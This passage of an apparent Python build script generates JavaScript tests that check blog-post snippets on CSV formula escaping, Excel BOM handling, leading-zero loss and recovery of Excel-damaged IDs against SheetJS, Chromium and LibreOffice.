  // toCsv output: never a formula, and the added quote is part of the cell text.
  risky.forEach((t, i) => assert.deepStrictEqual(cell(plain, "B" + (i + 1)), { t: "s", v: escapeFormula(t), f: undefined }, t));
  // Evaluate formulas off (token 13 false): no formulas at all.
  const off = convert(csv, filter + ",,0,false,false,false,false,false,false,false");
  for (const [a, c] of Object.entries(off)) if (a[0] !== "!") assert.strictEqual(c.f, undefined, "off " + a);
  // Quoted field as text (token 7 true): quoted cells stay text, the unquoted one is still a formula.
  const quoted = convert(csv, filter + ",,0,true");
  assert.deepStrictEqual(cell(quoted, "A1"), { t: "s", v: "=1+2", f: undefined });
  assert.strictEqual(quoted["A" + (risky.length + 1)].f, "1+2");
});
ok("fi: SheetJS writes strings from aoa_to_sheet as text in .xlsx", () => {
  const ws = fiX.utils.aoa_to_sheet([["=1+2", "@SUM(A1)", "-5"]]);
  const wb = fiX.utils.book_new();
  fiX.utils.book_append_sheet(wb, ws, "S");
  const back = fiX.read(fiX.write(wb, { type: "buffer", bookType: "xlsx" })).Sheets.S;
  for (const [a, v] of [["A1", "=1+2"], ["B1", "@SUM(A1)"], ["C1", "-5"]]) {
    assert.strictEqual(back[a].t, "s"); assert.strictEqual(back[a].v, v); assert.strictEqual(back[a].f, undefined);
  }
});
ok("fi: same results in Chromium", async () => {
  let chromium;
  try { ({ chromium } = require("playwright")); } catch (e) { if (process.env.CI) throw e; console.log("SKIP fi chromium (no playwright)"); return; }
  const browser = await chromium.launch();
  try {
    const page = await browser.newPage();
    const rows = [fiStrings, [-5, 12.5, null, 1e21]];
    const got = await page.evaluate(([src, rows]) => {
      const f = new Function(src + "\nreturn [toCsv, escapeFormula, unescapeFormula];")();
      return [f[0](rows), f[0](rows, ";"), rows[0].map((t) => f[2](f[1](t)))];
    }, [fiSrc, rows]);
    assert.deepStrictEqual(got, [toCsv(rows), toCsv(rows, ";"), fiStrings]);
  } finally { await browser.close(); }
});
ok("fi: downloadCsv saves the exact text in Chromium", async () => {
  let chromium;
  try { ({ chromium } = require("playwright")); } catch (e) { if (process.env.CI) throw e; console.log("SKIP fi download (no playwright)"); return; }
  const browser = await chromium.launch();
  try {
    const page = await browser.newPage({ acceptDownloads: true });
    const rows = [["Name", "Note"], ["Ana", "=1+2"], ["Bo", "Caf\u00e9 \"x\""], ["Cy", -5]];
    const [download] = await Promise.all([
      page.waitForEvent("download"),
      page.evaluate(([src, dl, rows]) => { new Function("rows", src + "\n" + dl)(rows); }, [fiSrc, %%FI_DOWNLOAD_JSON%%, rows]),
    ]);
    assert.strictEqual(download.suggestedFilename(), "export.csv");
    const fs = require("fs");
    const got = fs.readFileSync(await download.path(), "utf8");
    assert.strictEqual(got, toCsv(rows));
  } finally { await browser.close(); }
});
ok("fi: snippets have no invisible or non-ASCII characters", () => {
  for (const s of %%FI_ALL_JSON%%) assert(/^[\x0a\x20-\x7e]*$/.test(s));
});
}
"""
for _k in _fi_names:
    FI_TESTS = FI_TESTS.replace("%%" + _k + "%%", globals()[_k])
    FI_TESTS = FI_TESTS.replace("%%" + _k + "_JSON%%", _json.dumps(globals()[_k]))
FI_TESTS = FI_TESTS.replace("%%FI_TABLE_JSON%%", _json.dumps(_fi_table))
FI_TESTS = FI_TESTS.replace("%%FI_ALL_JSON%%", _json.dumps([globals()[k] for k in _fi_names]))
assert "%%" not in FI_TESTS
out += FI_TESTS
_xl_names = ["XL_MOJIBAKE", "XL_BOM", "XL_NODE", "XL_STRIP", "XL_CHECK", "XL_EXAMPLE", "XL_XLSX", "XL_XLSX_NODE"]
_xl_post = open(os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "content/posts/csv-export-excel-bom-leading-zeros-javascript.html")).read()
_xl_table = []
for _t, _row in _re.findall(r'<tr class="xl" data-text="([^"]*)">(.*?)</tr>', _xl_post, _re.S):
    _cells = [_html.unescape(_re.sub(r"<[^>]+>", "", c)).strip() for c in _re.findall(r"<td>(.*?)</td>", _row, _re.S)]
    _xl_table.append([_html.unescape(_t), _cells[1]])
assert len(_xl_table) == 16, len(_xl_table)
XL_TESTS = r"""
// --- blog/csv-export-excel-bom-leading-zeros-javascript ---
{
const xlX = require(process.env.XLSX_MODULE || "xlsx");
const xlFs = require("fs");
const xlOs = require("os");
const xlPath = require("path");
const xlCheck = new Function(%%XL_CHECK_JSON%% + "\nreturn { excelChanges, findExcelChanges, EXCEL_CHANGES };")();
const xlBomSrc = %%XL_BOM_JSON%%;
// The toXlsx function without the import line and the writeFile call.
const xlXlsxFn = %%XL_XLSX_JSON%%.replace('import * as XLSX from "xlsx";\n', "").split("\n// Browser: this")[0];
const toXlsx = new Function("XLSX", xlXlsxFn + "\nreturn toXlsx;")(xlX);
const xlTmp = () => xlFs.mkdtempSync(xlPath.join(xlOs.tmpdir(), "xl-"));
const xlRows = [
  ["Code", "Tracking", "Part", "Name", "Qty"],
  ["00123", "12345678901234567890", "12E3", "Caf\u00e9", 5],
  [7, "0.5", "SEPT2", "007 Bond", 0],
  [null, "", "1E5", "x", 1],
];
const xlCsv = xlRows.map((row) => row.map((v) => (v === null ? "" : '"' + String(v).replaceAll('"', '""') + '"')).join(",") + "\r\n").join("");

ok("xl: the mojibake line gives what the comment says", () => {
  const got = new Function(%%XL_MOJIBAKE_JSON%%.replace("new TextDecoder", "return new TextDecoder"))();
  assert.strictEqual(got, "Caf\u00c3\u00a9");
  assert(%%XL_MOJIBAKE_JSON%%.includes('"Caf\\u00c3\\u00a9" (shows as Caf\u00c3\u00a9)'));
});
ok("xl: Node writes the BOM as EF BB BF and readFileSync keeps it", () => {
  const dir = xlTmp(); const prev = process.cwd(); process.chdir(dir);
  try {
    const BOM = "\ufeff"; const csv = xlCsv;
    new Function("BOM", "csv", "writeFileSync", %%XL_NODE_JSON%%.replace('import { writeFileSync } from "node:fs";\n', ""))(BOM, csv, xlFs.writeFileSync);
    const bytes = xlFs.readFileSync("export.csv");
    assert.deepStrictEqual([...bytes.subarray(0, 3)], [0xef, 0xbb, 0xbf]);
    assert(bytes.subarray(3).equals(Buffer.from(csv, "utf8")));
    const raw = xlFs.readFileSync("export.csv", "utf8");
    assert.strictEqual(raw[0], BOM);
    assert.strictEqual(raw.split(",")[0], '"\ufeffCode"'.replace('"\ufeff', '\ufeff"'));
    const strip = new Function("BOM", "readFileSync", %%XL_STRIP_JSON%%.replace('import { readFileSync } from "node:fs";\n', "") + "\nreturn [text, stripBom];")(BOM, xlFs.readFileSync);
    assert.strictEqual(strip[0], csv);
    assert.strictEqual(strip[1]("Code"), "Code");
    assert.strictEqual(strip[1](BOM + BOM + "Code"), BOM + "Code"); // removes one only
    assert.strictEqual(new TextDecoder().decode(bytes), csv);
  } finally { process.chdir(prev); }
});
ok("xl: SheetJS keeps the BOM and the quotes from a string, not from bytes", () => {
  const text = "\ufeff" + xlCsv;
  const fromString = xlX.read(text, { type: "string" }).Sheets.Sheet1.A1.v;
  const fromBytes = xlX.read(Buffer.from(text, "utf8"), { type: "buffer" }).Sheets.Sheet1.A1.v;
  assert.strictEqual(fromBytes, "Code");
  assert.strictEqual(fromString, "\ufeff\"Code\"");
  assert.strictEqual(xlX.read(text.slice(1), { type: "string" }).Sheets.Sheet1.A1.v, "Code");
});
ok("xl: excelChange table rows give what the post says", () => {
  for (const [text, want] of %%XL_TABLE_JSON%%) {
    const got = xlCheck.excelChanges(text);
    assert.strictEqual(got.length ? got.join("; ") : "none", want, text);
  }
});
ok("xl: excelChanges edge cases", () => {
  const { excelChanges } = xlCheck;
  const LZ = "loses its leading zeros", LONG = "keeps only 15 significant digits", SHOWN = "is shown in scientific notation", PLUS = "loses its plus sign", SCI = "becomes a number in scientific notation";
  assert.deepStrictEqual(excelChanges("123456789012345"), [SHOWN]);
  assert.deepStrictEqual(excelChanges("123456789012"), [SHOWN]);
  assert.deepStrictEqual(excelChanges("12345678901.5"), []);
  assert.deepStrictEqual(excelChanges("+819012345678"), [PLUS, SHOWN]);
  assert.deepStrictEqual(excelChanges("+5"), [PLUS]);
  assert.deepStrictEqual(excelChanges("-12345678901234567890"), [LONG]);
  assert.deepStrictEqual(excelChanges("-1e5"), [SCI]);
  assert.deepStrictEqual(excelChanges("+81 90 1234 5678"), []);
  assert.deepStrictEqual(excelChanges("1234567890123456"), [LONG]);
  assert.deepStrictEqual(excelChanges("1.234567890123456"), [LONG]);
  assert.deepStrictEqual(excelChanges("0.123456789012345"), []);
  assert.deepStrictEqual(excelChanges("01234567890123456789"), [LZ, LONG]);
  assert.deepStrictEqual(excelChanges("0000000000000001234"), [LZ]);
  assert.deepStrictEqual(excelChanges("00"), [LZ]);
  assert.deepStrictEqual(excelChanges("1e5"), [SCI]);
  assert.deepStrictEqual(excelChanges("1E+05"), [SCI]);
  assert.deepStrictEqual(excelChanges("1.2.3"), []);
  assert.deepStrictEqual(excelChanges("00123\n"), []);
  assert.deepStrictEqual(excelChanges("0x1F"), []);
  assert.deepStrictEqual(excelChanges("1,234"), []);
  assert.strictEqual(xlCheck.EXCEL_CHANGES.length, 6);
  assert.deepStrictEqual(excelChanges("1000000000000000000"), [SHOWN]);
  assert.deepStrictEqual(excelChanges("1.50000000000000000"), []);
  assert.deepStrictEqual(excelChanges("1234567890123450"), [SHOWN]);
  assert.deepStrictEqual(excelChanges("007.50"), [LZ]);
  assert.deepStrictEqual(excelChanges("-007"), [LZ]);
  for (const t of ["$5", "1,234", "5%", "TRUE", "2026-12-16 10:30", " 00123", "12:30", "1.2.2026", "1.10", "", "0", "12E"]) assert.deepStrictEqual(excelChanges(t), [], t);
});
ok("xl: the date rule reports date shapes and leaves other codes alone", () => {
  const { excelChanges } = xlCheck;
  for (const t of ["SEPT2", "MARCH1", "MAR1", "DEC1", "sep-2026", "September 5", "Mar 5, 2026", "Mar 5 2026", "2-Dec", "3MAR26", "16 December 2026",
    "12/2", "1/2", "3/4", "1/47", "11-53", "1-2-3", "12/2026", "12/16/2026", "2026-12", "2026-12-16", "JUN32", "MAY5", "JULY4"])
    assert.deepStrictEqual(excelChanges(t), ["may become a date"], t);
  for (const t of ["MARK1", "MAYO5", "SEPTA2", "DECK1", "MAR", "March", "555-1234", "123-45", "1234-5678", "SKU-10", "A1-2", "AUG12345", "12-", "1/2/3/4", "SEPT2\n"])
    assert.deepStrictEqual(excelChanges(t), [], t);
});
ok("xl: findExcelChanges example gives what the comment says", () => {
  const src = %%XL_EXAMPLE_JSON%%;
  const [first, second] = src.split("\n\nconst columns = ");
  const parse = (text) => eval("(" + text.split("\n").filter((l) => l.startsWith("//")).map((l) => l.slice(3)).join("\n") + ")");
  const [found, columns, rows] = new Function("findExcelChanges", src + "\nreturn [found, columns, rows];")(xlCheck.findExcelChanges);
  assert.deepStrictEqual(found, parse(first));
  assert.deepStrictEqual(columns, parse(second));
  // Without skipColumns the real dates are reported too.
  assert.strictEqual(xlCheck.findExcelChanges(rows).filter((f) => f.column === "Shipped").length, 2);
  // The reported columns work as textColumns.
  assert.strictEqual(toXlsx(rows, columns).Sheets.Export.C3.v, "SEPT2");
});
ok("xl: findExcelChanges checks the header, skips numbers and handles ragged rows", () => {
  const got = xlCheck.findExcelChanges([["007", "Name"], [123, "00", "0012"], []]);
  const LZ = ["loses its leading zeros"];
  assert.deepStrictEqual(got, [
    { row: 1, column: "007", value: "007", changes: LZ },
    { row: 2, column: "Name", value: "00", changes: LZ },
    { row: 2, column: undefined, value: "0012", changes: LZ },
  ]);
  assert.deepStrictEqual(xlCheck.findExcelChanges([]), []);
  // Whole numbers and BigInt become the same digits in a CSV; other values are skipped.
  const nums = xlCheck.findExcelChanges([["A"], [4901234567894], [12345678901234567890n], [0.1 + 0.2], [null], [true], [5], [NaN]]);
  assert.deepStrictEqual(nums.map((f) => [f.row, f.value, f.changes]), [
    [2, "4901234567894", ["is shown in scientific notation"]],
    [3, "12345678901234567890", ["keeps only 15 significant digits"]],
  ]);
});
ok("xl: toXlsx writes text cells that SheetJS reads back exactly", () => {
  const wb = toXlsx(xlRows, ["Code", "Tracking", "Part"]);
  const back = xlX.read(xlX.write(wb, { type: "buffer", bookType: "xlsx" }), { type: "buffer", cellNF: true });
  assert.deepStrictEqual(back.SheetNames, ["Export"]);
  const s = back.Sheets.Export;
  for (const [a, v] of [["A2", "00123"], ["B2", "12345678901234567890"], ["C2", "12E3"], ["A3", "7"], ["B3", "0.5"], ["C3", "SEPT2"], ["B4", ""], ["C4", "1E5"]]) {
    assert.strictEqual(s[a].t, "s", a); assert.strictEqual(s[a].v, v, a); assert.strictEqual(s[a].z, "@", a);
  }
  assert.strictEqual(s.A4, undefined); // null stays empty
  assert.strictEqual(s.E2.t, "n"); assert.strictEqual(s.E2.v, 5);
  assert.strictEqual(s.D2.v, "Caf\u00e9");
  assert.strictEqual(s.A1.v, "Code");
  assert.notStrictEqual(String(Number("12345678901234567890")), "12345678901234567890");
});
ok("xl: toXlsx rejects what it cannot write", () => {
  assert.throws(() => toXlsx(xlRows, ["Code", "SKU"]), (e) => e instanceof Error && e.message === "No column named SKU");
  assert.throws(() => toXlsx([], ["Code"]), /No column named Code/);
  assert.throws(() => toXlsx([["Code"], [new Date(0)]], ["Code"]), (e) => e instanceof TypeError && e.message === "Code, row 2: pass this value as a string");
  assert.throws(() => toXlsx([["Code"], [true]], ["Code"]), /row 2: pass this/);
  assert.throws(() => toXlsx([["Code"], [NaN]], ["Code"]), /row 2: pass this/);
  assert.throws(() => toXlsx([["Code"], ["a"], [Infinity]], ["Code"]), /Code, row 3: pass this/);
  assert.throws(() => toXlsx([["Code"], [Number("12345678901234567890")]], ["Code"]), /row 2: pass this/);
  assert.strictEqual(toXlsx([["Code"], [12345678901234567890n]], ["Code"]).Sheets.Export.A2.v, "12345678901234567890");
  assert.strictEqual(toXlsx([["Code"], [1.5]], ["Code"]).Sheets.Export.A2.v, "1.5");
  const iso = toXlsx([["Code", "Day"], ["1", "2026-12-16"]], ["Code"]).Sheets.Export.B2;
  assert.deepStrictEqual([iso.t, iso.v], ["s", "2026-12-16"]);
  assert.throws(() => toXlsx([["Code", "Code"], ["1", "2"]], ["Code"]), (e) => e.message === "More than one column named Code");
  assert.strictEqual(toXlsx([["A", "A", "Code"], [1, 2, "03"]], ["Code"]).Sheets.Export.C2.v, "03");
  assert.strictEqual(toXlsx([["Code"], [7]], ["Code"]).Sheets.Export.A2.w, undefined);
  const plain = toXlsx(xlRows, []);
  assert.strictEqual(plain.Sheets.Export.A3.t, "n");
});
ok("xl: XLSX.writeFile from the snippet writes export.xlsx in Node", () => {
  const dir = xlTmp(); const prev = process.cwd(); process.chdir(dir);
  try {
    new Function("XLSX", "rows", %%XL_XLSX_JSON%%.replace('import * as XLSX from "xlsx";\n', ""))(xlX, xlRows);
    assert.strictEqual(xlX.readFile("export.xlsx").Sheets.Export.A2.v, "00123");
  } finally { process.chdir(prev); }
});
ok("xl: the Node snippet works as an ES module with the installed SheetJS", () => {
  const { execFileSync } = require("child_process");
  const dir = xlTmp();
  xlFs.mkdirSync(xlPath.join(dir, "node_modules"));
  const pkg = xlPath.dirname(require.resolve(process.env.XLSX_MODULE || "xlsx"));
  xlFs.symlinkSync(pkg, xlPath.join(dir, "node_modules", "xlsx"));
  // The real import lines run here; only the browser call is left out.
  const src = %%XL_XLSX_JSON%%.split("\n// Browser: this")[0] + "\nconst rows = " + JSON.stringify(xlRows) + ";\n" + %%XL_XLSX_NODE_JSON%%;
  xlFs.writeFileSync(xlPath.join(dir, "run.mjs"), src);
  execFileSync(process.execPath, ["run.mjs"], { cwd: dir, stdio: "pipe" });
  assert.strictEqual(xlX.read(xlFs.readFileSync(xlPath.join(dir, "export.xlsx")), { type: "buffer" }).Sheets.Export.A2.v, "00123");
});
ok("xl: LibreOffice Calc converts the CSV and keeps the .xlsx text", () => {
  const { execFileSync } = require("child_process");
  try { execFileSync("soffice", ["--version"], { encoding: "utf8" }); }
  catch (e) { if (process.env.CI) throw e; console.log("SKIP xl libreoffice (no soffice)"); return; }
  const dir = xlTmp();
  const run = (args) => execFileSync("soffice", ["-env:UserInstallation=file://" + dir + "/profile", "--headless", ...args, "--outdir", dir], { stdio: "pipe", timeout: 90000 });
  xlFs.writeFileSync(xlPath.join(dir, "export.csv"), "\ufeff" + xlCsv);
  run(["--infilter=CSV:44,34,76,1", "--convert-to", "xlsx", xlPath.join(dir, "export.csv")]);
  const c = xlX.readFile(xlPath.join(dir, "export.xlsx")).Sheets;
  const cs = c[Object.keys(c)[0]];
  assert.strictEqual(cs.A1.v, "Code"); // the BOM is not part of the header
  assert.strictEqual(cs.D2.v, "Caf\u00e9");
  assert.strictEqual(cs.A2.t, "n"); assert.strictEqual(cs.A2.v, 123);
  assert.strictEqual(cs.B2.t, "n"); assert.notStrictEqual(String(cs.B2.v), "12345678901234567890");
  assert.strictEqual(cs.C2.t, "n"); assert.strictEqual(cs.C2.v, 12000);
  assert.strictEqual(cs.B3.v, 0.5); assert.strictEqual(cs.C3.t, "s"); // SEPT2 stays text in Calc, as the post says
  const pre = xlPath.join(dir, "p"); xlFs.mkdirSync(pre);
  xlFs.writeFileSync(xlPath.join(pre, "prefix.csv"), '"Code"\r\n"\'00123"\r\n"\t00123"\r\n"1.10"\r\n"+819012345678"\r\n');
  execFileSync("soffice", ["-env:UserInstallation=file://" + dir + "/profile", "--headless", "--infilter=CSV:44,34,76,1", "--convert-to", "xlsx", "--outdir", pre, xlPath.join(pre, "prefix.csv")], { stdio: "pipe", timeout: 90000 });
  const ps = Object.values(xlX.readFile(xlPath.join(pre, "prefix.xlsx")).Sheets)[0];
  assert.deepStrictEqual([ps.A2.t, ps.A2.v, ps.A3.t, ps.A3.v], ["s", "'00123", "s", "\t00123"]);
  assert.deepStrictEqual([ps.A4.t, ps.A4.v], ["n", 1.1]);
  assert.deepStrictEqual([ps.A5.t, ps.A5.v], ["n", 819012345678]);
  const sub = xlPath.join(dir, "x"); xlFs.mkdirSync(sub);
  xlFs.writeFileSync(xlPath.join(sub, "ours.xlsx"), xlX.write(toXlsx(xlRows, ["Code", "Tracking", "Part"]), { type: "buffer", bookType: "xlsx" }));
  run(["--convert-to", "ods", xlPath.join(sub, "ours.xlsx")]);
  const o = xlX.readFile(xlPath.join(dir, "ours.ods")).Sheets;
  const os = o[Object.keys(o)[0]];
  for (const [a, v] of [["A2", "00123"], ["B2", "12345678901234567890"], ["C2", "12E3"], ["C3", "SEPT2"]]) { assert.strictEqual(os[a].t, "s", a); assert.strictEqual(os[a].v, v, a); }
});
ok("xl: downloads, BOM handling and toXlsx in Chromium", async () => {
  let chromium;
  try { ({ chromium } = require("playwright")); } catch (e) { if (process.env.CI) throw e; console.log("SKIP xl chromium (no playwright)"); return; }
  const browser = await chromium.launch();
  try {
    const page = await browser.newPage({ acceptDownloads: true });
    const csv = xlCsv;
    const [download] = await Promise.all([
      page.waitForEvent("download"),
      page.evaluate(([src, csv]) => { new Function("csv", src + "\ndownloadCsvForExcel(csv, 'export.csv');")(csv); }, [xlBomSrc, csv]),
    ]);
    assert.strictEqual(download.suggestedFilename(), "export.csv");
    const bytes = xlFs.readFileSync(await download.path());
    assert.deepStrictEqual([...bytes.subarray(0, 3)], [0xef, 0xbb, 0xbf]);
    assert(bytes.subarray(3).equals(Buffer.from(csv, "utf8")));
    // Without "BOM +", the charset in the type adds nothing.
    const [plain] = await Promise.all([
      page.waitForEvent("download"),
      page.evaluate(([src, csv]) => { new Function("csv", src.replace("[BOM + csv]", "[csv]") + "\ndownloadCsvForExcel(csv, 'plain.csv');")(csv); }, [xlBomSrc, csv]),
    ]);
    assert(xlFs.readFileSync(await plain.path()).equals(Buffer.from(csv, "utf8")));
    const got = await page.evaluate(async ([src, csv]) => {
      let error = null;
      try { new Function("csv", src + "\ndownloadCsvForExcel(BOM + csv, 'x.csv');")(csv); } catch (e) { error = e.message; }
      const bytes = new Uint8Array([0xef, 0xbb, 0xbf, ...new TextEncoder().encode(csv)]);
      return [error, await new File([bytes], "a.csv").text(), new TextDecoder().decode(bytes)];
    }, [xlBomSrc, csv]);
    assert.deepStrictEqual(got, ["csv already starts with a BOM", csv, csv]);
    await page.addScriptTag({ path: xlPath.join(xlPath.dirname(require.resolve(process.env.XLSX_MODULE || "xlsx")), "dist", "xlsx.full.min.js") });
    const [xdl] = await Promise.all([
      page.waitForEvent("download"),
      page.evaluate(([src, rows]) => { new Function("rows", src.replace('import * as XLSX from "xlsx";\n', ""))(rows); }, [%%XL_XLSX_JSON%%, xlRows]),
    ]);
    assert.strictEqual(xdl.suggestedFilename(), "export.xlsx");
    const s = xlX.read(xlFs.readFileSync(await xdl.path()), { type: "buffer" }).Sheets.Export;
    assert.strictEqual(s.A2.v, "00123"); assert.strictEqual(s.B2.v, "12345678901234567890"); assert.strictEqual(s.A3.v, "7");
  } finally { await browser.close(); }
});
ok("xl: escapeFormula from the formula post turns =\"00123\" into text", () => {
  const escapeFormula = new Function(%%XL_FI_ESCAPE_JSON%% + "\nreturn escapeFormula;")();
  assert.strictEqual(escapeFormula('="00123"'), "'=\"00123\"");
  assert.strictEqual(String(1e21), "1e+21");
});
ok("xl: snippets have no invisible characters", () => {
  for (const s of %%XL_ALL_JSON%%) assert(!/[\u0000-\u0009\u000b-\u001f\u007f-\u00a0\u00ad\u200b-\u200f\u2028-\u202e\u2060-\u2064\ufeff]/.test(s));
});
}
"""
for _k in _xl_names:
    XL_TESTS = XL_TESTS.replace("%%" + _k + "%%", globals()[_k])
    XL_TESTS = XL_TESTS.replace("%%" + _k + "_JSON%%", _json.dumps(globals()[_k]))
XL_TESTS = XL_TESTS.replace("%%XL_FI_ESCAPE_JSON%%", _json.dumps(FI_ESCAPE))
XL_TESTS = XL_TESTS.replace("%%XL_TABLE_JSON%%", _json.dumps(_xl_table))
XL_TESTS = XL_TESTS.replace("%%XL_ALL_JSON%%", _json.dumps([globals()[k] for k in _xl_names]))
assert "%%" not in XL_TESTS
out += XL_TESTS
_di_names = ["DI_PROBLEM", "DI_READ", "DI_FIND", "DI_EXAMPLE", "DI_LENGTH"]
_di_post = open(os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "content/posts/find-ids-damaged-by-excel-javascript.html")).read()
_di_table = []
for _t, _row in _re.findall(r'<tr class="di" data-text="([^"]*)">(.*?)</tr>', _di_post, _re.S):
    _cells = [_html.unescape(_re.sub(r"<[^>]+>", "", c)).strip() for c in _re.findall(r"<td>(.*?)</td>", _row, _re.S)]
    _di_table.append([_html.unescape(_t), _cells[1]])
assert len(_di_table) == 11, len(_di_table)
DI_TESTS = r"""
// --- blog/find-ids-damaged-by-excel-javascript ---
{
const diFs = require("fs"), diPath = require("path"), diOs = require("os");
const diX = require(process.env.XLSX_MODULE || "xlsx");
const noImport = (src) => src.replace('import * as XLSX from "xlsx";\n', "");
const diRead = new Function("XLSX", noImport(%%DI_READ_JSON%%) + "\nreturn { idText, readIdColumn };")(diX);
const diFind = new Function(%%DI_FIND_JSON%% + "\nreturn { asExcelNumber, findDamagedIds, SCIENTIFIC, DATE_TEXT };")();
const { readIdColumn } = diRead, { findDamagedIds, asExcelNumber } = diFind;
const diComment = (src) => src.split("\n").filter((l) => l.startsWith("//")).map((l) => l.slice(3)).join("\n");
const one = (text, options) => findDamagedIds([{ row: 2, text }], options)[0];
const diBook = (rows, formats = {}) => {
  const ws = diX.utils.aoa_to_sheet(rows);
  for (const [a, z] of Object.entries(formats)) ws[a].z = z;
  return diX.write({ SheetNames: ["S"], Sheets: { S: ws } }, { type: "buffer", bookType: "xlsx" });
};
ok("di: reading the CSV with and without raw gives what the comments say", () => {
  const src = noImport(%%DI_PROBLEM_JSON%%).replace(/^XLSX\.utils/gm, "results.push(XLSX.utils").replace(/\{ header: 1 \}\);/g, "{ header: 1 }));");
  const results = [];
  new Function("XLSX", "results", src)(diX, results);
  const want = src.split("\n").filter((l) => l.startsWith("//")).map((l) => eval(l.slice(3)));
  assert.strictEqual(want.length, 2);
  assert.deepStrictEqual(results, want);
});
ok("di: the stored-ID example gives what the comment says", () => {
  const src = %%DI_EXAMPLE_JSON%%;
  const got = new Function("readIdColumn", "findDamagedIds", src.replace("\nfindDamagedIds(", "\nreturn findDamagedIds("))(readIdColumn, findDamagedIds);
  assert.deepStrictEqual(got, eval("(" + diComment(src) + ")"));
});
ok("di: the fixed-length example gives what the comment says", () => {
  const src = %%DI_LENGTH_JSON%%;
  const got = new Function("findDamagedIds", src.replace("\nfindDamagedIds(", "\nreturn findDamagedIds("))(findDamagedIds);
  assert.deepStrictEqual(got, eval("(" + diComment(src) + ")"));
});
ok("di: the table rows give what the post says (no options)", () => {
  for (const [text, want] of %%DI_TABLE_JSON%%) assert.strictEqual(one(text)?.problem ?? "not reported", want, text);
});
ok("di: undamaged and unrelated text is not reported", () => {
  for (const t of ["4901234567894", "00123", "12E3", "SEPT2", "123456789012345", "1234567890123456", "A-100", "1.10", "4.9E12", "12/2", "Sept-2", "", "E+12", "9/2/202"])
    assert.strictEqual(one(t), undefined, t);
});
ok("di: a stored ID that fits nothing else is not reported", () => {
  for (const id of ["1234567890123450", "2-Sep", "4.9E+12", "123"]) assert.strictEqual(one(id, { knownIds: [id] }), undefined, id);
  assert.strictEqual(one("123", { knownIds: ["123"], length: 5 }), undefined);
  // But a second stored ID that Excel turns into the same text is.
  assert.deepStrictEqual(one("123", { knownIds: ["123", "00123"] }).candidates, ["123", "00123"]);
  assert.strictEqual(one("00123", { knownIds: ["123", "00123"] }), undefined);
  assert.deepStrictEqual(one("1234567890123450", { knownIds: ["1234567890123450", "1234567890123456"] }).candidates, ["1234567890123450", "1234567890123456"]);
});
ok("di: an E code stored as a number in .xlsx is found", () => {
  const cells = readIdColumn(diBook([["Code"], [12300000], [12300001]]), "Code");
  assert.deepStrictEqual(findDamagedIds(cells, { knownIds: ["123E5", "12300001"] }), [{ row: 2, text: "12300000", problem: "code read as a number", candidates: ["123E5"] }]);
  // Text that Excel would have changed was not converted, so it is left alone.
  assert.strictEqual(one("00123", { knownIds: ["123"] }), undefined);
  assert.strictEqual(one("12345678901234567", { knownIds: ["12345678901234599"] }), undefined);
  assert.strictEqual(one("12300000", { knownIds: ["55"] }), undefined);
});
ok("di: damage that was saved again is found", () => {
  assert.deepStrictEqual(one("4901230000000", { knownIds: ["4901234567894"], length: 13 }), { row: 2, text: "4901230000000", problem: "zeros after digit 6", candidates: ["4901234567894"] });
  assert.strictEqual(one("4901230000000", { knownIds: ["4901230000000"] }), undefined);
  assert.deepStrictEqual(one("12345600000000000000", { knownIds: ["12345601234567890123"] }).candidates, ["12345601234567890123"]);
  for (const t of ["49012300000", "4901231000000", "9999999999999"]) assert.strictEqual(one(t, { knownIds: ["55"] }), undefined, t);
});
ok("di: shorter scientific forms list the closest stored IDs first", () => {
  assert.deepStrictEqual(one("4.9E+12", { knownIds: ["4912345678901", "4900000123456"] }).candidates, ["4900000123456", "4912345678901"]);
  assert.deepStrictEqual(one("4.9012E+12", { knownIds: ["4901234567894", "4901200123456", "4902000000001"] }).candidates, ["4901200123456", "4901234567894"]);
  // 4.90E+12 saved again as a number.
  assert.deepStrictEqual(one("4900000000000", { knownIds: ["4901234567894", "4900000123456", "4912345678901"] }).candidates, ["4900000123456", "4901234567894", "4912345678901"]);
  // The same damage gives the same candidates, in short form and saved again.
  const knownIds = ["4901234567894", "4912345678901", "4950000000001"];
  for (const [short, long] of [["5E+12", "5000000000000"], ["4.9E+12", "4900000000000"], ["4.901E+12", "4901000000000"], ["4.9012E+12", "4901200000000"]]) {
    assert.deepStrictEqual(one(short, { knownIds }).candidates, one(long, { knownIds }).candidates, short);
    assert(one(long, { knownIds }).candidates.length > 0, long);
  }
  // Six digits left: not widened to three.
  assert.deepStrictEqual(one("4901230000000", { knownIds: ["4902234567894"] }).candidates, []);
});
ok("di: 5,000 equal short forms against 20,000 stored IDs stay fast", () => {
  const knownIds = Array.from({ length: 20000 }, (_, i) => String(4901230000000 + i));
  const start = Date.now();
  const found = findDamagedIds(Array.from({ length: 5000 }, (_, i) => ({ row: i + 2, text: "4.9E+12" })), { knownIds });
  assert(found.length === 5000 && found[4999].candidates.length === 20000);
  assert(Date.now() - start < 2000, String(Date.now() - start));
});
ok("di: labels and real round IDs", () => {
  assert.strictEqual(one("1", { knownIds: ["1E0"] }).problem, "code read as a number");
  assert.strictEqual(one("1", { knownIds: ["01"] }).problem, "too short");
  assert.strictEqual(one("100000000000").problem, "zeros after digit 6");
  assert.strictEqual(one("100000000000", { knownIds: ["100000000000"] }), undefined);
});
ok("di: month codes are matched to dates", () => {
  const knownIds = ["SEPT2", "Sep-02", "MARCH1", "MAR-1", "MARK1", "DEC32", "JUN0", "SEP2X", "12/2", "SEPTEMBER2"];
  assert.deepStrictEqual(one("2-Sep", { knownIds }).candidates, ["SEPT2", "Sep-02", "SEPTEMBER2"]);
  assert.deepStrictEqual(one("1-mar", { knownIds }).candidates, ["MARCH1", "MAR-1"]);
  for (const t of ["2-Dec", "Dec-32", "2-Sep-26", "9/2/2026"]) assert.deepStrictEqual(one(t, { knownIds }).candidates, [], t);
  assert.deepStrictEqual(one("2-Sep", { knownIds: ["2-Sep", "SEPT2"] }).candidates, ["2-Sep", "SEPT2"]);
  const cells = readIdColumn(diBook([["Code"], [46267]], { A2: "d-mmm" }), "Code");
  assert.deepStrictEqual(findDamagedIds(cells, { knownIds }), [{ row: 2, text: "2-Sep", problem: "date", candidates: ["SEPT2", "Sep-02", "SEPTEMBER2"] }]);
});
ok("di: empty cells are skipped and the header is case-sensitive", () => {
  const csv = new TextEncoder().encode("Code,Qty\n1,1\n,2\n3,3\n");
  assert.deepStrictEqual(readIdColumn(csv, "Code").map((c) => c.row), [2, 4]);
  assert.throws(() => readIdColumn(csv, "code"), /No column named code/);
});
